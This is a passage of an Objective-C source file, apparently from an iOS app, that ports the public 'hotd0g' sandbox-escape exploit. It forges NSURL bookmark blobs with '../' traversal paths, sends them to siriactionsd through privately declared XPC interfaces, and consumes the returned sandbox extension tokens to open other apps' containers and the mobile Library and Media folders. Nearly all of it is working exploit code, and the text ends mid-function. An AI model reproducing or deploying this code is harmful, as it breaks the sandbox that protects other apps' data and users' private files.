//
//  HotdogAccess.m
//  HotCards
//
//  hotd0g by Simon Münch (lostfnm), https://github.com/lostfnm/hotd0g — GPL-3.0-or-later.
//  The bookmark surgery and the three routes follow the public proof of concept
//  and the production port in kolbicz/WQFiles (WQHotdog.m, GPL-3.0-or-later).
//  See HotdogAccess.h for what the bug is.
//

#import "HotdogAccess.h"

#import <TargetConditionals.h>
#import <dlfcn.h>
#import <dirent.h>
#import <errno.h>
#import <fcntl.h>
#import <libkern/OSByteOrder.h>
#import <objc/message.h>
#import <string.h>
#import <sys/stat.h>
#import <unistd.h>

// Forward-declared only: no FileProvider object is ever built here. The wrapper
// the daemon returns is read by key-value coding, so the framework need not be
// linked.
@class FPSandboxingURLWrapper;

// The daemon's reply carries three arguments. A bare (id) reply block yields a
// misleading INTERRUPTED error, so the signature has to match exactly.
@protocol HDVoiceShortcuts <NSObject>
- (void)resolveBookmarkData:(NSData *)data
                 completion:(void (^)(FPSandboxingURLWrapper *wrapper, NSData *bookmark, NSError *error))completion;
@end

// NSXPCConnection's initializer and accessors are marked unavailable on iOS
// although the class and its machinery are present. Calling them through this
// locally-declared protocol compiles and runs.
@protocol HDXPCConnection <NSObject>
- (instancetype)initWithMachServiceName:(NSString *)name options:(NSUInteger)options;
@property (readwrite, retain) NSXPCInterface *remoteObjectInterface;
- (void)setInterruptionHandler:(void (^)(void))handler;
- (void)setInvalidationHandler:(void (^)(void))handler;
- (id)remoteObjectProxyWithErrorHandler:(void (^)(NSError *error))handler;
- (void)resume;
- (void)invalidate;
@end

@protocol HDXPCInterface <NSObject>
+ (id)interfaceWithProtocol:(Protocol *)protocol;
- (void)setClasses:(NSSet<Class> *)classes forSelector:(SEL)sel argumentIndex:(NSUInteger)arg ofReply:(BOOL)ofReply;
@end

#pragma mark - state

static NSRecursiveLock *HDLock(void)
{
    static NSRecursiveLock *lock;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ lock = [NSRecursiveLock new]; });
    return lock;
}

static HDLogBlock gLogger = nil;
static NSString *gStatus = @"not probed yet";
static BOOL gConnected = NO;
static id gConnection = nil;
static id<HDVoiceShortcuts> gProxy = nil;
static CFAbsoluteTime gLastConnectFailure = 0;
static NSData *gCarrierBM = nil;
static NSString *gCarrierBlob = nil;
static BOOL gCarrierSearched = NO;
static CFAbsoluteTime gLastCarrierAttempt = 0;
static NSMutableDictionary<NSString *, NSNumber *> *gFailedPaths = nil;

// A failed connection is retried after a short delay (a cold siriactionsd), so
// a broken signature does not make every grant wait for the timeout.
static const NSTimeInterval kHDConnectRetry = 5.0;
// A folder that just failed is retried after a few seconds.
static const NSTimeInterval kHDFailureRetry = 6.0;
// The automatic carrier search finds nothing on a device without iCloud Drive,
// however often it is asked.
static const NSTimeInterval kHDCarrierSearchRetry = 300.0;
static const NSTimeInterval kHDResolveTimeout = 8.0;

static NSString *const kHDCarrierPreference = @"HotdogCarrierBookmark.v1";

void HDSetLogger(HDLogBlock logger)
{
    gLogger = [logger copy];
}

static void HDLog(NSString *format, ...)
{
    va_list ap;
    va_start(ap, format);
    NSString *line = [[NSString alloc] initWithFormat:format arguments:ap];
    va_end(ap);
    fprintf(stdout, "[hotdog] %s\n", line.UTF8String ?: "(null)");
    fflush(stdout);
    NSLog(@"[hotdog] %@", line);
    HDLogBlock logger = gLogger;
    if (logger) logger(line);
}

static void HDSetStatus(NSString *status)
{
    NSRecursiveLock *lock = HDLock();
    [lock lock];
    gStatus = [status copy] ?: @"unknown";
    [lock unlock];
}

NSString *HDStatus(void)
{
    NSRecursiveLock *lock = HDLock();
    [lock lock];
    NSString *status = [gStatus copy] ?: NSLocalizedString(@"not probed yet", nil);
    [lock unlock];
    return status;
}

static BOOL HDPathRecentlyFailed(NSString *path)
{
    NSRecursiveLock *lock = HDLock();
    [lock lock];
    NSNumber *at = gFailedPaths[path];
    BOOL recent = at != nil && CFAbsoluteTimeGetCurrent() - at.doubleValue < kHDFailureRetry;
    [lock unlock];
    return recent;
}

static void HDNoteFailure(NSString *path)
{
    NSRecursiveLock *lock = HDLock();
    [lock lock];
    if (!gFailedPaths) gFailedPaths = [NSMutableDictionary new];
    if (gFailedPaths.count > 2048) [gFailedPaths removeAllObjects];
    gFailedPaths[path] = @(CFAbsoluteTimeGetCurrent());
    [lock unlock];
}

static void HDClearFailures(void)
{
    NSRecursiveLock *lock = HDLock();
    [lock lock];
    [gFailedPaths removeAllObjects];
    [lock unlock];
}

#pragma mark - sandbox extension primitives

static int64_t HDConsume(const char *token)
{
    typedef int64_t (*consume_fn)(const char *);
    static consume_fn consume;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ consume = (consume_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_consume"); });
    return consume ? consume(token) : -1;
}

static void HDReleaseHandle(int64_t handle)
{
    typedef int (*release_fn)(int64_t);
    static release_fn release;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ release = (release_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_release"); });
    if (release && handle >= 0) release(handle);
}

void HDRelease(int64_t handle)
{
    HDReleaseHandle(handle);
}

// A reply can carry two more extensions (a promised file, the original
// document). They are consumed so the grant is complete, and the oldest are
// released: the kernel limits how many extensions a process holds.
static void HDHoldExtra(int64_t handle)
{
    if (handle < 0) return;
    static NSMutableArray<NSNumber *> *held;
    static NSLock *lock;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ held = [NSMutableArray new]; lock = [NSLock new]; });
    [lock lock];
    [held addObject:@(handle)];
    NSMutableArray<NSNumber *> *old = [NSMutableArray new];
    while (held.count > 32) {
        [old addObject:held.firstObject];
        [held removeObjectAtIndex:0];
    }
    [lock unlock];
    for (NSNumber *h in old) HDReleaseHandle(h.longLongValue);
}

static int64_t HDConsumeScope(NSData *scope)
{
    if (!scope.length) return -1;
    NSMutableData *z = [scope mutableCopy];
    char nul = 0;
    [z appendBytes:&nul length:1];
    return HDConsume((const char *)z.bytes);
}

// A path is usable after a token when it can be opened or listed. The daemon
// may answer with a parent (a "../" traversal), so the request itself is tried
// instead of trusting the reply's URL spelling.
static BOOL HDOpenable(NSString *path)
{
    const char *p = path.fileSystemRepresentation;
    if (!p) return NO;
    DIR *d = opendir(p);
    if (d) {
        closedir(d);
        return YES;
    }
    int fd = open(p, O_RDONLY | O_CLOEXEC | O_NONBLOCK);
    if (fd >= 0) {
        close(fd);
        return YES;
    }
    return NO;
}

#pragma mark - routes

static NSString *const kHDContainersRoot = @"/private/var/mobile/Containers";
static NSString *const kHDMediaRoot = @"/private/var/mobile/Media";
static NSString *const kHDLibraryRoot = @"/private/var/mobile/Library";
static NSString *const kHDMobileRoot = @"/private/var/mobile";
static NSString *const kHDPhotosProvider = @"com.apple.mobileslideshow.PhotosFileProvider";
static NSString *const kHDLocalStorageProvider = @"com.apple.FileProvider.LocalStorage";

static NSString *HDNormalize(NSString *path)
{
    // Standardize first, then add /private: on some releases standardizing
    // returns the /var spelling, and prefixing first would leave the two mixed.
    NSString *p = (path ?: @"").stringByStandardizingPath;
    if ([p hasPrefix:@"/var/"]) p = [@"/private" stringByAppendingString:p];
    return p;
}

static BOOL HDUnder(NSString *path, NSString *root)
{
    return [path isEqualToString:root] || [path hasPrefix:[root stringByAppendingString:@"/"]];
}

BOOL HDSupportsPath(NSString *path)
{
    NSString *canonical = HDNormalize(path);
    return [canonical isEqualToString:kHDMobileRoot] ||
           HDUnder(canonical, kHDContainersRoot) ||
           HDUnder(canonical, kHDMediaRoot) ||
           HDUnder(canonical, kHDLibraryRoot);
}

// PhotosFileProvider's own tree sits four levels under Containers. Climbing out
// with "../" reaches Containers (4), the mobile home (5), Media and Library
// (5, then into each).
static NSString *HDPhotosItem(NSString *canonical)
{
    if ([canonical isEqualToString:kHDMobileRoot]) return @"../../../../..";
    if ([canonical isEqualToString:kHDMediaRoot]) return @"../../../../../Media";
    if (HDUnder(canonical, kHDMediaRoot))
        return [@"../../../../../Media" stringByAppendingString:[canonical substringFromIndex:kHDMediaRoot.length]];
    if ([canonical isEqualToString:kHDLibraryRoot]) return @"../../../../../Library";
    if (HDUnder(canonical, kHDLibraryRoot))
        return [@"../../../../../Library" stringByAppendingString:[canonical substringFromIndex:kHDLibraryRoot.length]];
    if ([canonical isEqualToString:kHDContainersRoot]) return @"../../../..";
    if (HDUnder(canonical, kHDContainersRoot))
        return [@"../../../../" stringByAppendingString:[canonical substringFromIndex:kHDContainersRoot.length + 1]];
    return nil;
}

#pragma mark - bookmark blob surgery

// A bookmark (NSURL bookmark data) is a header, a body of length-typed records,
// and a table of contents mapping keys to record offsets. One key's record (the
// FileProvider identifier, key 0x2070) is read, and the blob is rebuilt with
// that one record replaced, preserving every other record and the TOC chain.

static uint32_t HDBookmarkRead32(NSData *d, NSUInteger off, BOOL *ok)
{
    if (off + 4 > d.length) {
        *ok = NO;
        return 0;
    }
    uint32_t v = 0;
    [d getBytes:&v range:NSMakeRange(off, 4)];
    return OSSwapLittleToHostInt32(v);
}

// Record offset for a table-of-contents key, or UINT32_MAX. Walks the whole chain.
static uint32_t HDBookmarkKeyOffset(NSData *bm, uint32_t hdr, uint32_t key)
{
    BOOL ok = YES;
    uint32_t tocOff = HDBookmarkRead32(bm, hdr, &ok);
    int guard = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = hdr + tocOff;
        uint32_t next = HDBookmarkRead32(bm, t + 12, &ok);
        uint32_t count = HDBookmarkRead32(bm, t + 16, &ok);
        if (!ok || count > 256) break;
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t k = HDBookmarkRead32(bm, e, &ok);
            uint32_t o = HDBookmarkRead32(bm, e + 4, &ok);
            if (!ok) break;
            if (k == key) return o;
        }
        tocOff = next;
    }
    return UINT32_MAX;
}

// Appends one record, 4-byte aligned, and returns its new offset (from hdr).
static uint32_t HDBookmarkAppend(NSMutableData *body, uint32_t type, const void *data, uint32_t len)
{
    while (body.length % 4) {
        uint8_t z = 0;
        [body appendBytes:&z length:1];
    }
    uint32_t off = (uint32_t)body.length;
    uint32_t l = OSSwapHostToLittleInt32(len), t = OSSwapHostToLittleInt32(type);
    [body appendBytes:&l length:4];
    [body appendBytes:&t length:4];
    if (len) [body appendBytes:data length:len];
    while (body.length % 4) {
        uint8_t z = 0;
        [body appendBytes:&z length:1];
    }
    return off;
}

// Re-emits the record at oldOff into body, following array records (0x0601),
// which hold child offsets, and substituting the one leaf being replaced.
static uint32_t HDBookmarkEmit(NSData *src, uint32_t hdr, uint32_t oldOff,
                               NSMutableData *body, NSMutableDictionary *memo,
                               uint32_t leafOldOff, NSData *leaf, uint32_t leafType, BOOL *bad)
{
    if (*bad) return 0;
    if (oldOff == leafOldOff && leaf)
        return HDBookmarkAppend(body, leafType, leaf.bytes, (uint32_t)leaf.length);
    NSNumber *seen = memo[@(oldOff)];
    if (seen) return seen.unsignedIntValue;

    BOOL ok = YES;
    NSUInteger base = hdr + oldOff;
    uint32_t len = HDBookmarkRead32(src, base, &ok);
    uint32_t type = HDBookmarkRead32(src, base + 4, &ok);
    if (!ok || base + 8 + len > src.length) {
        *bad = YES;
        return 0;
    }

    uint32_t newOff;
    if (type == 0x0601) {
        NSMutableArray *children = [NSMutableArray array];
        for (uint32_t i = 0; i + 4 <= len; i += 4) {
            uint32_t c = HDBookmarkRead32(src, base + 8 + i, &ok);
            if (!ok) {
                *bad = YES;
                return 0;
            }
            [children addObject:@(HDBookmarkEmit(src, hdr, c, body, memo, leafOldOff, leaf, leafType, bad))];
            if (*bad) return 0;
        }
        NSMutableData *offs = [NSMutableData data];
        for (NSNumber *n in children) {
            uint32_t v = OSSwapHostToLittleInt32(n.unsignedIntValue);
            [offs appendBytes:&v length:4];
        }
        newOff = HDBookmarkAppend(body, 0x0601, offs.bytes, (uint32_t)offs.length);
    } else {
        newOff = HDBookmarkAppend(body, type, (const uint8_t *)src.bytes + base + 8, len);
    }
    memo[@(oldOff)] = @(newOff);
    return newOff;
}

NSData *HDBookmarkRecord(NSData *bookmark, uint32_t key)
{
    BOOL ok = YES;
    uint32_t hdr = HDBookmarkRead32(bookmark, 12, &ok);
    if (!ok) return nil;
    uint32_t off = HDBookmarkKeyOffset(bookmark, hdr, key);
    if (off == UINT32_MAX) return nil;
    NSUInteger base = hdr + off;
    uint32_t len = HDBookmarkRead32(bookmark, base, &ok);
    if (!ok || base + 8 + len > bookmark.length) return nil;
    return [bookmark subdataWithRange:NSMakeRange(base + 8, len)];
}

NSArray<NSNumber *> *HDBookmarkKeys(NSData *bookmark)
{
    BOOL ok = YES;
    uint32_t hdr = HDBookmarkRead32(bookmark, 12, &ok);
    if (!ok || hdr < 16 || hdr > bookmark.length) return @[];
    NSMutableArray<NSNumber *> *keys = [NSMutableArray array];
    uint32_t tocOff = HDBookmarkRead32(bookmark, hdr, &ok);
    int guard = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = hdr + tocOff;
        uint32_t next = HDBookmarkRead32(bookmark, t + 12, &ok);
        uint32_t count = HDBookmarkRead32(bookmark, t + 16, &ok);
        if (!ok || count > 256) break;
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t k = HDBookmarkRead32(bookmark, e, &ok);
            if (!ok) break;
            [keys addObject:@(k)];
        }
        tocOff = next;
    }
    return keys;
}

// Reads the table of contents into per-TOC identifier and entry lists.
static BOOL HDBookmarkReadTOC(NSData *src, uint32_t hdr,
                              NSMutableArray<NSNumber *> *tocIDs,
                              NSMutableArray<NSArray *> *tocEntries)
{
    BOOL ok = YES;
    uint32_t tocOff = HDBookmarkRead32(src, hdr, &ok);
    int guard = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = hdr + tocOff;
        uint32_t tid = HDBookmarkRead32(src, t + 8, &ok);
        uint32_t next = HDBookmarkRead32(src, t + 12, &ok);
        uint32_t count = HDBookmarkRead32(src, t + 16, &ok);
        if (!ok || count > 256) return NO;
        NSMutableArray *ents = [NSMutableArray array];
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t k = HDBookmarkRead32(src, e, &ok);
            uint32_t o = HDBookmarkRead32(src, e + 4, &ok);
            if (!ok) return NO;
            [ents addObject:@[@(k), @(o)]];
        }
        [tocIDs addObject:@(tid)];
        [tocEntries addObject:ents];
        tocOff = next;
    }
    return tocIDs.count > 0;
}

// Writes the records and a fresh table of contents after the original header.
static NSData *HDBookmarkAssemble(NSData *src, uint32_t hdr,
                                  NSArray<NSNumber *> *tocIDs,
                                  NSArray<NSArray *> *tocEntries,
                                  uint32_t leafOldOff, NSData *leaf, uint32_t leafType)
{
    NSMutableData *body = [NSMutableData data];
    uint32_t zero = 0;
    [body appendBytes:&zero length:4];   // offset 0 is reserved for the first-TOC pointer
    NSMutableDictionary *memo = [NSMutableDictionary dictionary];
    BOOL bad = NO;
    NSMutableArray<NSArray *> *newEntries = [NSMutableArray array];
    for (NSArray *ents in tocEntries) {
        NSMutableArray *ne = [NSMutableArray array];
        for (NSArray *kv in ents) {
            uint32_t n = HDBookmarkEmit(src, hdr, [kv[1] unsignedIntValue], body, memo,
                                        leafOldOff, leaf, leafType, &bad);
            if (bad) return nil;
            [ne addObject:@[kv[0], @(n)]];
        }
        [newEntries addObject:ne];
    }

    NSMutableArray<NSNumber *> *tocOffsets = [NSMutableArray array];
    for (NSUInteger i = 0; i < newEntries.count; i++) {
        while (body.length % 4) {
            uint8_t z = 0;
            [body appendBytes:&z length:1];
        }
        [tocOffsets addObject:@(body.length)];
        NSArray *ne = newEntries[i];
        uint32_t count = (uint32_t)ne.count, size = 20 + count * 12 - 8;
        uint32_t magic = 0xfffffffe, tid = [tocIDs[i] unsignedIntValue], next = 0, v;
        v = OSSwapHostToLittleInt32(size);  [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(magic); [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(tid);   [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(next);  [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(count); [body appendBytes:&v length:4];
        for (NSArray *kv in ne) {
            v = OSSwapHostToLittleInt32([kv[0] unsignedIntValue]); [body appendBytes:&v length:4];
            v = OSSwapHostToLittleInt32([kv[1] unsignedIntValue]); [body appendBytes:&v length:4];
            v = 0; [body appendBytes:&v length:4];
        }
    }
    for (NSUInteger i = 0; i + 1 < tocOffsets.count; i++) {
        uint32_t nextOff = OSSwapHostToLittleInt32([tocOffsets[i + 1] unsignedIntValue]);
        [body replaceBytesInRange:NSMakeRange([tocOffsets[i] unsignedIntValue] + 12, 4) withBytes:&nextOff length:4];
    }
    uint32_t firstTOC = OSSwapHostToLittleInt32([tocOffsets[0] unsignedIntValue]);
    [body replaceBytesInRange:NSMakeRange(0, 4) withBytes:&firstTOC length:4];

    NSMutableData *out = [NSMutableData dataWithBytes:src.bytes length:hdr];
    [out appendData:body];
    uint32_t total = OSSwapHostToLittleInt32((uint32_t)out.length);
    [out replaceBytesInRange:NSMakeRange(4, 4) withBytes:&total length:4];
    return out;
}

NSData *HDBookmarkRebuild(NSData *bookmark, uint32_t key, NSData *record, uint32_t type)
{
    BOOL ok = YES;
    uint32_t hdr = HDBookmarkRead32(bookmark, 12, &ok);
    if (!ok || hdr < 16 || hdr > bookmark.length) return nil;
    uint32_t targetOff = HDBookmarkKeyOffset(bookmark, hdr, key);
    if (targetOff == UINT32_MAX) return nil;   // only an existing key is replaced

    NSMutableArray<NSNumber *> *tocIDs = [NSMutableArray array];
    NSMutableArray<NSArray *> *tocEntries = [NSMutableArray array];
    if (!HDBookmarkReadTOC(bookmark, hdr, tocIDs, tocEntries)) return nil;

    return HDBookmarkAssemble(bookmark, hdr, tocIDs, tocEntries, targetOff, record, type);
}

NSData *HDBookmarkWithoutExtensions(NSData *bookmark)
{
    BOOL ok = YES;
    uint32_t hdr = HDBookmarkRead32(bookmark, 12, &ok);
    if (!ok || hdr < 16 || hdr > bookmark.length) return bookmark;
    if (HDBookmarkKeyOffset(bookmark, hdr, 0xf080) == UINT32_MAX &&
        HDBookmarkKeyOffset(bookmark, hdr, 0xf081) == UINT32_MAX) return bookmark;

    NSMutableArray<NSNumber *> *tocIDs = [NSMutableArray array];
    NSMutableArray<NSArray *> *tocEntries = [NSMutableArray array];
    if (!HDBookmarkReadTOC(bookmark, hdr, tocIDs, tocEntries)) return bookmark;
    for (NSMutableArray *ents in tocEntries) {
        NSMutableArray *kept = [NSMutableArray array];
        for (NSArray *kv in ents) {
            uint32_t k = [kv[0] unsignedIntValue];
            if (k == 0xf080 || k == 0xf081) continue;
            [kept addObject:kv];
        }
        [ents setArray:kept];
    }
    NSData *out = HDBookmarkAssemble(bookmark, hdr, tocIDs, tocEntries, UINT32_MAX, nil, 0);
    return out ?: bookmark;
}

// What the daemon is sent: folder requests without their sandbox extension, so
// siriactionsd has none to leak. The startup probe keeps its own: on some
// releases the daemon reads through it and refuses without.
static NSData *HDOutgoingBookmark(NSData *bm, BOOL probe)
{
    if (probe) return bm;
    NSData *stripped = HDBookmarkWithoutExtensions(bm);
    static dispatch_once_t logged;
    if (stripped.length != bm.length) {
        dispatch_once(&logged, ^{
            HDLog(@"sending bookmarks without their sandbox extension (%lu -> %lu bytes), so siriactionsd has none to leak",
                  (unsigned long)bm.length, (unsigned long)stripped.length);
        });
    }
    return stripped;
}

#pragma mark - the carrier bookmark

// A real FileProvider bookmark supplies the opaque prefix the daemon expects.
// The vulnerable resolve path does not recheck it against the replacement
// provider/domain/item, so a bookmark from LocalStorage ("On My iPhone") is as
// usable as one from iCloud Drive.

// The blob is base64 and may itself contain "/", so split at the provider
// ("/com.") instead of taking the second "/"-separated component.
static BOOL HDParseFileProviderBlob(NSString *fpid, NSString **outBlob)
{
    if (![fpid isKindOfClass:NSString.class] || ![fpid hasPrefix:@"fp:/"]) return NO;
    NSRange provider = [fpid rangeOfString:@"/com." options:0 range:NSMakeRange(4, fpid.length - 4)];
    if (provider.location != NSNotFound && provider.location > 4) {
        NSString *blob = [fpid substringWithRange:NSMakeRange(4, provider.location - 4)];
        if (blob.length) {
            if (outBlob) *outBlob = blob;
            return YES;
        }
    }
    NSArray<NSString *> *parts = [fpid componentsSeparatedByString:@"/"];
    if (parts.count >= 4 && [parts[1] length]) {
        if (outBlob) *outBlob = parts[1];
        return YES;
    }
    return NO;
}

// Validate a bookmark's FileProvider identifier (key 0x2070) and lift the blob.
static BOOL HDCarrierFromBookmark(NSData *b, NSData **outBM, NSString **outBlob)
{
    if (!b.length) return NO;
    NSData *rec = HDBookmarkRecord(b, 0x2070);
    NSString *fpid = rec ? [[NSString alloc] initWithData:rec encoding:NSUTF8StringEncoding] : nil;
    NSString *blob = nil;
    if (!HDParseFileProviderBlob(fpid, &blob)) return NO;
    if (outBM) *outBM = b;
    if (outBlob) *outBlob = blob;
    return YES;
}

static BOOL HDBookmarkFor(NSString *path, NSData **outBM, NSError **outError)
{
    NSError *e = nil;
    NSData *bm = [[NSURL fileURLWithPath:path] bookmarkDataWithOptions:0
                                        includingResourceValuesForKeys:nil
                                                         relativeToURL:nil
                                                                 error:&e];
    if (outBM) *outBM = bm;
    if (outError) *outError = e;
    return bm.length > 0;
}

// Bookmark a URL and lift the opaque blob from its FileProvider identifier.
// `label` names the source in the log without exposing the blob itself.
static BOOL HDCarrierFromURL(NSURL *url, NSString *label, NSData **outBM, NSString **outBlob)
{
    BOOL scoped = [url startAccessingSecurityScopedResource];
    NSData *b = nil;
    NSError *e = nil;
    BOOL made = HDBookmarkFor(url.path, &b, &e);
    if (scoped) [url stopAccessingSecurityScopedResource];
    if (!made) {
        HDLog(@"carrier %@: bookmark failed (%@ %ld)", label, e.domain, (long)e.code);
        return NO;
    }
    if (!HDCarrierFromBookmark(b, outBM, outBlob)) {
        HDLog(@"carrier %@: bookmark has no FileProvider identifier", label);
        return NO;
    }
    HDLog(@"carrier from %@", label);
    return YES;
}

static BOOL HDCarrierFrom(NSString *path, NSData **outBM, NSString **outBlob)
{
    struct stat st;
    if (lstat(path.fileSystemRepresentation, &st) != 0) {
        HDLog(@"carrier %@: not present (errno %d)", path.lastPathComponent, errno);
        return NO;
    }
    return HDCarrierFromURL([NSURL fileURLWithPath:path], path.lastPathComponent, outBM, outBlob);
}

// Scan a folder for any real FileProvider bookmark (the folder itself or one of
// up to 16 children, depth-first).
static BOOL HDScanCarrierDir(NSString *dir, NSUInteger depth, NSData **outBM, NSString **outBlob)
{
    NSData *b = nil;
    if (HDBookmarkFor(dir, &b, NULL) && HDCarrierFromBookmark(b, outBM, outBlob)) return YES;
    if (depth == 0) return NO;
    NSArray<NSString *> *entries = [NSFileManager.defaultManager contentsOfDirectoryAtPath:dir error:NULL];
    if (!entries) return NO;
    NSUInteger checked = 0;
    for (NSString *entry in [entries sortedArrayUsingSelector:@selector(compare:)]) {
        if ([entry hasPrefix:@"."]) continue;
        NSString *child = [dir stringByAppendingPathComponent:entry];
        if (HDBookmarkFor(child, &b, NULL) && HDCarrierFromBookmark(b, outBM, outBlob)) return YES;
        if (depth > 1 && HDScanCarrierDir(child, depth - 1, outBM, outBlob)) return YES;
        if (++checked >= 16) break;
    }
    return NO;
}

static NSArray<NSString *> *HDMobileDocumentCandidates(void)
{
    NSMutableArray<NSString *> *out = [NSMutableArray array];
    NSString *docs = [kHDLibraryRoot stringByAppendingPathComponent:@"Mobile Documents"];
    [out addObject:docs];
    [out addObject:[docs stringByAppendingPathComponent:@"com~apple~CloudDocs"]];
    NSArray<NSString *> *children = [NSFileManager.defaultManager contentsOfDirectoryAtPath:docs error:NULL];
    for (NSString *child in [children sortedArrayUsingSelector:@selector(compare:)]) {
        if ([child hasPrefix:@"."] || [child isEqualToString:@"com~apple~CloudDocs"]) continue;
        [out addObject:[docs stringByAppendingPathComponent:child]];
    }
    return out;
}

// A shared "File Provider Storage" folder is the on-disk half of an "On My
// iPhone" provider. The App Group parent is normally denied, so this is only a
// convenience; the document picker is the reliable route.
static BOOL HDFileProviderStorageCarrier(NSData **outBM, NSString **outBlob)
{
    NSString *root = @"/private/var/mobile/Containers/Shared/AppGroup";
    NSArray<NSString *> *children = [NSFileManager.defaultManager contentsOfDirectoryAtPath:root error:NULL];
    for (NSString *child in children) {
        NSString *storage = [[root stringByAppendingPathComponent:child]
                             stringByAppendingPathComponent:@"File Provider Storage"];
        struct stat st;
        if (lstat(storage.fileSystemRepresentation, &st) != 0 || !S_ISDIR(st.st_mode)) continue;
        if (HDScanCarrierDir(storage, 2, outBM, outBlob)) {
            HDLog(@"carrier from File Provider Storage (%@)", child);
            return YES;
        }
    }
    return NO;
}

static BOOL HDResolveBookmark(NSData *bm, NSString **outPath, NSData **outScope,
                              NSTimeInterval timeout, NSString **outError);

// The first automatic lookup. With iCloud Drive on, the Mobile Documents
// bookmark is itself a FileProvider bookmark; otherwise resolving it gives
// temporary access so the provider folders inside can be bookmarked.
static BOOL HDFindAutomaticCarrier(NSData **outBM, NSString **outBlob)
{
    // The app's own Documents folder is shared in Files (UIFileSharingEnabled),
    // so it belongs to the LocalStorage domain and its bookmark carries a
    // FileProvider identifier. It needs no access to anything else.
    NSString *ownDocs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    if (ownDocs.length && HDCarrierFrom(ownDocs, outBM, outBlob)) {
        HDLog(@"carrier is the app's own Documents folder");
        return YES;
    }

    NSString *docs = [kHDLibraryRoot stringByAppendingPathComponent:@"Mobile Documents"];
    NSData *docsBM = nil;
    NSError *docsError = nil;
    if (HDBookmarkFor(docs, &docsBM, &docsError) && docsBM.length) {
        if (HDCarrierFromBookmark(docsBM, outBM, outBlob)) {
            HDLog(@"carrier is the Mobile Documents bookmark");
            return YES;
        }
        // Access to the folder first, or a denied parent looks like a missing
        // CloudDocs directory when its bookmark is made below.
        NSData *scope = nil;
        NSString *error = nil;
        if (HDResolveBookmark(docsBM, NULL, &scope, 4.0, &error) && scope.length) {
            HDHoldExtra(HDConsumeScope(scope));
            HDLog(@"Mobile Documents bootstrap granted");
        } else {
            HDLog(@"Mobile Documents bootstrap failed (%@)", error ?: @"no token");
        }
    } else {
        HDLog(@"Mobile Documents bookmark failed (%@ %ld)", docsError.domain, (long)docsError.code);
    }

    for (NSString *candidate in HDMobileDocumentCandidates()) {
        if (HDCarrierFrom(candidate, outBM, outBlob)) return YES;
    }
    if (HDScanCarrierDir(docs, 2, outBM, outBlob)) {
        HDLog(@"carrier from a Mobile Documents child");
        return YES;
    }
    if (HDFileProviderStorageCarrier(outBM, outBlob)) return YES;
    return NO;
}

static void HDInstallCarrier(NSData *bm, NSString *blob)
{
    NSRecursiveLock *lock = HDLock();
    [lock lock];
    gCarrierBM = bm;
    gCarrierBlob = blob;
    gCarrierSearched = YES;
    [NSUserDefaults.standardUserDefaults setObject:bm forKey:kHDCarrierPreference];
    [lock unlock];
    HDClearFailures();
}

// Prefer the explicitly chosen or persisted carrier. Only when none exists are
// the automatic sources tried. Unlike dispatch_once, this cache can be replaced
// after a successful picker result even when the first lookup failed.
static BOOL HDCarrier(NSData **outBM, NSString **outBlob)
{
    NSRecursiveLock *lock = HDLock();
    [lock lock];
    if (gCarrierBM.length && gCarrierBlob.length) {
        if (outBM) *outBM = gCarrierBM;
        if (outBlob) *outBlob = gCarrierBlob;
        [lock unlock];
        return YES;
    }
    CFAbsoluteTime now = CFAbsoluteTimeGetCurrent();
    if (gCarrierSearched && now - gLastCarrierAttempt < kHDCarrierSearchRetry) {
        [lock unlock];
        return NO;
    }
    gCarrierSearched = YES;
    gLastCarrierAttempt = now;
    [lock unlock];

    NSData *bm = nil;
    NSString *blob = nil;
    NSData *saved = [NSUserDefaults.standardUserDefaults dataForKey:kHDCarrierPreference];
    if (HDCarrierFromBookmark(saved, &bm, &blob)) {
        HDInstallCarrier(bm, blob);
        HDLog(@"using the saved FileProvider carrier");
    } else {
        if (saved) [NSUserDefaults.standardUserDefaults removeObjectForKey:kHDCarrierPreference];
        if (HDFindAutomaticCarrier(&bm, &blob)) HDInstallCarrier(bm, blob);
    }
    BOOL ok = bm.length && blob.length;
    if (!ok) {
        NSString *reason = NSLocalizedString(@"no FileProvider carrier; choose a folder under On My iPhone", nil);
        HDLog(@"%@", reason);
        HDSetStatus(reason);
    } else if (outBM && outBlob) {
        *outBM = bm;
        *outBlob = blob;
    }
    return ok;
}

BOOL HDSetCarrierURL(NSURL *url)
{
    if (!url.isFileURL) return NO;
    NSData *bm = nil;
    NSString *blob = nil;
    if (!HDCarrierFromURL(url, url.lastPathComponent ?: @"picked item", &bm, &blob)) return NO;
    HDInstallCarrier(bm, blob);
    HDLog(@"carrier saved (%lu bookmark bytes)", (unsigned long)bm.length);
    return YES;
}

BOOL HDHasCarrier(void)
{
    NSRecursiveLock *lock = HDLock();
    [lock lock];
    BOOL ready = gCarrierBM.length && gCarrierBlob.length;
    [lock unlock];
    if (ready) return YES;
    NSData *saved = [NSUserDefaults.standardUserDefaults dataForKey:kHDCarrierPreference];
    if (HDCarrierFromBookmark(saved, NULL, NULL)) return YES;
    // A cheap look at the automatic sources: bookmark creation only, no XPC.
    NSString *ownDocs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    NSData *ownBM = nil;
    if (ownDocs.length && HDBookmarkFor(ownDocs, &ownBM, NULL) && HDCarrierFromBookmark(ownBM, NULL, NULL)) return YES;
    NSString *docs = [kHDLibraryRoot stringByAppendingPathComponent:@"Mobile Documents"];
    NSData *docsBM = nil;
    if (HDBookmarkFor(docs, &docsBM, NULL) && HDCarrierFromBookmark(docsBM, NULL, NULL)) return YES;
    NSData *cloudBM = nil;
